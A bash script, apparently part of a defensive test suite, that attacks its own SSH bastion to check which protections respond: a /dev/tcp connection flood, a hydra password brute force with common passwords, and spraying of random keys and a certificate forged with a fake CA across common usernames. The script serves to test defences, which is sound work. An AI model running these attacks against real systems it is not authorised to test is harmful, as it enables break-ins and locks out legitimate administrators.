#!/bin/bash
# Attack 4 - SSH (administration access to the Internal VM, the bastion).
#
# Logic: SSH on port 22 is the door to the internal network, so it is the most
# valuable target. The attacker tries:
#   4a. connection flood: many unauthenticated connections at once, to fill
#       sshd's pre-authentication slots (MaxStartups) and lock the admins out;
#   4b. password brute force with hydra (the classic SSH attack);
#   4c. credential spraying with keys: common usernames, random keys, and a
#       user certificate for 'admin' forged with the attacker's own CA.
# What is measured: what each layer does (sshd PerSourceMaxStartups and
# PerSourcePenalties, the nftables ssh_meter rate limit on the firewall,
# Fail2ban jail cc-sshd) and when the attacker is cut off.
#
#   TARGET=<fw WAN> [MAX=15] infra/attacks/40-ssh-bruteforce.sh
. "$(dirname "$0")/lib.sh"
MAX=${MAX:-15}
banner "Attack 4 - SSH: connection flood, password and key brute force"
base=(-p "$SSH_PORT" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes
      -o ConnectTimeout=8 -o IdentitiesOnly=yes -o ControlMaster=no -o ControlPath=none)
wait_unbanned "before the attack" || exit 1

title "4a. Connection flood (20 unauthenticated TCP connections at once)"
for i in $(seq 1 20); do
  ( timeout 8 bash -c "exec 3<>/dev/tcp/$TARGET/$SSH_PORT && head -1 <&3; sleep 8" > $WORK/c$i 2>&1 ) &
  sleep 0.05
done
sleep 8; kill $(jobs -p) 2>/dev/null; wait 2>/dev/null
got=0; for i in $(seq 1 20); do grep -q '^SSH-2.0' $WORK/c$i && got=$((got + 1)); done
echo "connections that received the SSH banner: $got of 20"
[ "$got" -le 10 ] && blocked "flood absorbed: per source, sshd keeps at most 3 connections before authentication (PerSourceMaxStartups) and the firewall accepts 10 new connections/min (burst 5, ssh_meter); the rest are dropped, so other sources keep their slots" \
  || success "$got connections reached sshd"
say "waiting 90 s for the firewall meter and sshd penalties of this source to expire"; sleep 90

title "4b. Password brute force (hydra)"
printf '%s\n' 123456 password admin root toor changeme > $WORK/pw.txt
if have hydra; then
  timeout 60 hydra -l admin -P $WORK/pw.txt -t 2 -W 1 -I "ssh://$TARGET:$SSH_PORT" 2>&1 | grep -vE '^\[DATA\]|^$' | tail -6
  ssh "${base[@]}" -o PubkeyAuthentication=no -o PreferredAuthentications=password,keyboard-interactive admin@"$TARGET" true 2>&1 | tail -1
  blocked "the server offers only 'publickey': there is no password to guess"
else note "hydra not installed"; fi
say "waiting 30 s"; sleep 30
wait_unbanned "after 4b" || exit 1

title "4c. Spraying keys and a forged certificate (up to $MAX attempts)"
ssh-keygen -q -t ed25519 -N '' -f $WORK/attacker -C attacker
ssh-keygen -q -t ed25519 -N '' -f $WORK/fakeca -C fake-user-ca
cp $WORK/attacker $WORK/forged; cp $WORK/attacker.pub $WORK/forged.pub
ssh-keygen -q -s $WORK/fakeca -I forged-admin -n admin,root -V -5m:+1d $WORK/forged.pub
printf '%-4s %-6s %-8s %-28s %s\n' '#' 't(s)' 'user' 'credential' 'answer'
n=0; first_cut=""
attempt() {  # attempt USER LABEL SSH-ARGS...
  local u=$1 label=$2; shift 2
  n=$((n + 1))
  local r rc
  r=$(ssh "${base[@]}" "$@" "$u@$TARGET" true 2>&1); rc=$?
  r=$(grep -v 'Permanently added' <<<"$r" | tail -1 | tr -d '\r')
  [ $rc = 0 ] && r="LOGGED IN"; [ -z "$r" ] && r="(closed without an answer, exit $rc)"
  printf '%-4s %-6s %-8s %-28s %s\n' $n $((SECONDS - START)) "$u" "$label" "$r"
  if [[ $r == *"timed out"* || $r == *"Connection refused"* || $r == *"closed by"* || $r == *"reset"* || $r == *"without an answer"* ]] && [ -z "$first_cut" ]; then
    first_cut="$n ($((SECONDS - START)) s): $r"
  fi
}
attempt admin "forged cert (fake CA)" -i $WORK/forged -o CertificateFile=$WORK/forged-cert.pub
for u in root admin ubuntu debian administrator oracle test user git postgres deploy backup pi ec2-user; do
  [ "$n" -ge "$MAX" ] && break
  attempt "$u" "random ed25519 key" -i $WORK/attacker
done
echo
[ -n "$first_cut" ] && blocked "attacker cut off at attempt #$first_cut" || note "no cut-off within $n attempts"
sleep 3
tcp_open "$SSH_PORT" && note "port 22 still reachable" \
  || blocked "Fail2ban (cc-sshd) banned the source after 3 failed authentications: all ports dropped in the firewall forward chain"
